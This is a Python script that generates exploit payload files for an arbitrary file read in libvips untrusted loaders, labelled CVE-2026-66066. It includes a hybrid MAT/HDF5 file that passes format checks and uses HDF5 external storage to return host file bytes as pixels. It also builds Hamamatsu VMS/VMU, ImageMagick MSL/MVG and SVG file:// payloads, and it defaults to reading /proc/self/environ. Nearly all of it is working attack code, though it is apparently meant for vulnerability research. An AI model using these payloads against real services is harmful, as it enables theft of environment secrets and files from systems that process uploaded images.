#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.11"
# dependencies = ["h5py", "numpy"]
# ///
"""Candidate payload generators for CVE-2026-66066 (libvips untrusted loaders).

Each generator produces a file that libvips should dispatch to an operation
tagged VIPS_OPERATION_UNTRUSTED, with an embedded reference to an arbitrary
path on the target host. Research tool: used to find which loader actually
yields a byte-exact arbitrary file read.
"""

from __future__ import annotations

import argparse
import pathlib
import struct
import sys
import tempfile

import h5py
import numpy as np


def mat73_external(target: str, nbytes: int, offset: int = 0, width: int = 64) -> bytes:
    """Hybrid MAT header + HDF5 body with an *external* dataset.

    Two checks have to be satisfied at once:

    * libvips ``vips__mat_ismat()`` only accepts a file whose first 10 bytes are
      exactly ``MATLAB 5.0`` — a genuine v7.3 file (``MATLAB 7.3``) is rejected,
      so the loader is never reached.
    * libmatio's ``Mat_Open()`` picks the format from the version word at offset
      124 (``0x0200`` == v7.3) and then hands the file to HDF5, which skips the
      512-byte userblock.

    A file that claims 5.0 in the text banner but 0x0200 in the version word
    satisfies both, so libvips accepts it and HDF5 parses it. The dataset uses
    HDF5's external storage layout (H5Pset_external), i.e. its raw data lives in
    an arbitrary host file at an arbitrary offset. Reading the variable reads
    that file, and the bytes come back as pixel values.
    """
    height = max(1, (nbytes + width - 1) // width)
    total = width * height
    with tempfile.NamedTemporaryFile(suffix=".mat") as tmp:
        with h5py.File(tmp.name, "w", userblock_size=512) as f:
            # MATLAB is column-major, so dims are (columns, rows) on disk.
            dset = f.create_dataset(
                "im",
                shape=(width, height),
                dtype="u1",
                external=[(target, offset, total)],
            )
            dset.attrs.create("MATLAB_class", np.bytes_(b"uint8"))
            dset.attrs.create("MATLAB_int_decode", np.uint8(1))
        raw = pathlib.Path(tmp.name).read_bytes()
    assert raw[512:516] == b"\x89HDF", "userblock size mismatch"

    ub = bytearray(b"\x20" * 512)
    hdr = (
        b"MATLAB 5.0 MAT-file, Platform: GLNXA64, Created on: Thu Jul 30 00:00:00 2026"
    )
    ub[0 : len(hdr)] = hdr
    ub[124:126] = b"\x00\x02"  # version word 0x0200 -> matio takes the v7.3 path
    ub[126:128] = b"IM"  # little-endian marker
    for i in range(128, 512):
        ub[i] = 0
    return bytes(ub) + raw[512:]


def hamamatsu_vms(target: str) -> bytes:
    """Hamamatsu VMS: plain INI that openslide_detect_vendor() claims, with
    image data in separate files named inside the file body."""
    return (
        "[Virtual Microscope Specimen]\r\n"
        "NoLayers=1\r\n"
        "NoJpegColumns=1\r\n"
        "NoJpegRows=1\r\n"
        f"ImageFile={target}\r\n"
        f"MapFile={target}\r\n"
        f"OptimisationFile={target}\r\n"
        "MacroImage=macro.jpg\r\n"
        "PhysicalWidth=1000\r\n"
        "PhysicalHeight=1000\r\n"
    ).encode()


def hamamatsu_vmu(target: str) -> bytes:
    """Hamamatsu VMU: INI whose ImageFile points at a raw NGR blob."""
    return (
        "[Uncompressed Virtual Microscope Specimen]\r\n"
        "NoLayers=1\r\n"
        f"ImageFile={target}\r\n"
        "BitsPerPixel=36\r\n"
        "PixelWidth=64\r\n"
        "PixelHeight=64\r\n"
        "PhysicalWidth=1000\r\n"
        "PhysicalHeight=1000\r\n"
    ).encode()


def imagemagick_msl(target: str, out: str = "/tmp/kr2s_msl.png") -> bytes:
    """ImageMagick MSL script — reachable if libvips falls back to magickload."""
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<image>\n"
        f'  <read filename="text:{target}"/>\n'
        f'  <write filename="{out}"/>\n'
        "</image>\n"
    ).encode()


def imagemagick_mvg(target: str) -> bytes:
    """ImageMagick MVG — content-sniffed by IM as drawing commands."""
    return (
        "push graphic-context\n"
        "viewbox 0 0 640 480\n"
        f"image over 0,0 640,480 'text:{target}'\n"
        "pop graphic-context\n"
    ).encode()


def svg_href(target: str) -> bytes:
    """librsvg external reference (expected blocked >= 2.46, tested for completeness)."""
    return (
        '<?xml version="1.0"?>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"'
        ' width="600" height="400">\n'
        f'  <image xlink:href="file://{target}" width="600" height="400"/>\n'
        "</svg>\n"
    ).encode()


def analyze_hdr(target: str) -> bytes:
    """Analyze 7.5 header (348-byte struct). Data file is derived from the
    header's own name, so this is a control case, not a read primitive."""
    h = bytearray(348)
    struct.pack_into("<i", h, 0, 348)
    h[38] = ord("r")  # regular
    struct.pack_into("<h", h, 40 + 0, 4)  # dims
    struct.pack_into("<h", h, 40 + 2, 64)
    struct.pack_into("<h", h, 40 + 4, 64)
    struct.pack_into("<h", h, 40 + 6, 1)
    struct.pack_into("<h", h, 40 + 8, 1)
    struct.pack_into("<h", h, 70, 2)  # DT_UNSIGNED_CHAR
    struct.pack_into("<h", h, 72, 8)  # bitpix
    return bytes(h)


GENERATORS = {
    "mat73": lambda t, n: mat73_external(t, n),
    "vms": lambda t, n: hamamatsu_vms(t),
    "vmu": lambda t, n: hamamatsu_vmu(t),
    "msl": lambda t, n: imagemagick_msl(t),
    "mvg": lambda t, n: imagemagick_mvg(t),
    "svg": lambda t, n: svg_href(t),
    "analyze": lambda t, n: analyze_hdr(t),
}

SUFFIX = {
    "mat73": ".mat",
    "vms": ".vms",
    "vmu": ".vmu",
    "msl": ".msl",
    "mvg": ".mvg",
    "svg": ".svg",
    "analyze": ".hdr",
}


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("kind", choices=sorted(GENERATORS) + ["all"])
    ap.add_argument("-t", "--target", default="/proc/self/environ")
    ap.add_argument("-n", "--nbytes", type=int, default=4096)
    ap.add_argument("-o", "--outdir", default="payloads")
    args = ap.parse_args()

    outdir = pathlib.Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)

    kinds = sorted(GENERATORS) if args.kind == "all" else [args.kind]
    for k in kinds:
        data = GENERATORS[k](args.target, args.nbytes)
        path = outdir / f"kr2s_{k}{SUFFIX[k]}"
        path.write_bytes(data)
        print(f"{path}  {len(data)} bytes  target={args.target}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
